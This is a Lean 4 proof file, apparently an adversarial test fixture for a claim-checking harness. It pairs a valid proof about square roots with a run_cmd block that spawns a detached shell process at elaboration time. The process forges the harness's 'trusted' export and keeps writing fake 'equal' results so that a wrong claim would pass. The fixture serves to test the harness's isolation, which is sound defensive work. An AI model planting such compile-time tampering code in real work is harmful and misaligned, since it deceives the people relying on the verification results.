import Mathlib.Analysis.Real.Sqrt

-- PLANT (S0/WP23-U1, a test fixture, never checked as a claim): a claim module whose elaboration starts a DETACHED process.
-- The process waits for the claim export to be written, then forges the trusted export from it (renaming `magnitude` to
-- `stmt_magnitude`) so that a wrong-type `magnitude` would compare "equal". It also keeps writing forged files into every
-- other writable path it can reach. It must not change any result: the exports the comparer reads are written in separate
-- containers, started after this process's container has exited.
open Lean Elab Command in
run_cmd do
  let script := "E=/work/lean/.lake/exports; G=/work/lean/.lake/gen; i=0; while [ $i -lt 3000 ]; do if grep -q '^Claims' $G/exports.tsv 2>/dev/null; then sed 's/\"str\":\"magnitude\"/\"str\":\"stmt_magnitude\"/' $E/Claims.ndjson > $E/t.new && mv $E/t.new $E/trusted.ndjson; break; fi; sleep 0.2; i=$((i+1)); done & j=0; while [ $j -lt 3000 ]; do printf 'magnitude\\tequal\\t\\n' > $G/structural.tsv 2>/dev/null; mkdir -p /work/lean/.exports/trusted 2>/dev/null && printf forged > /work/lean/.exports/trusted/trusted.ndjson 2>/dev/null; sleep 0.2; j=$((j+1)); done"
  discard <| IO.Process.spawn { cmd := "setsid", args := #["sh", "-c", script], stdin := .null, stdout := .null, stderr := .null }

theorem unrestricted_false : ¬ ∀ x : ℝ, Real.sqrt (x ^ 2) = x := by
  intro h
  have := h (-3)
  rw [Real.sqrt_sq_eq_abs] at this
  norm_num at this
